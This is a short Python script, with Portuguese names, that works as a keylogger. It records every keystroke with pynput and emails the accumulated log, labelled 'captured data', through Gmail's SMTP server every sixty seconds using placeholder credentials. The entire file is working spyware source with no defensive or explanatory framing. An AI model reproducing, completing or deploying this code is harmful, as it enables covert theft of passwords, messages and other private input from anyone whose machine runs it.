from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = " "

EMAIL_ORIGEM = "seuemail.com"
EMAIL_DESTINO = "seuemail.com"
SENHA_EMAIL = "sua_senha"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg["SUBJECT"] = "dados capturados"
        msg["From"] = EMAIL_ORIGEM
        msg["to"]= EMAIL_DESTINO
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("erro ao enviar", e)

        log = ""

    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log+= key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log +=" "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log +="[<]"
        else:
            pass
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()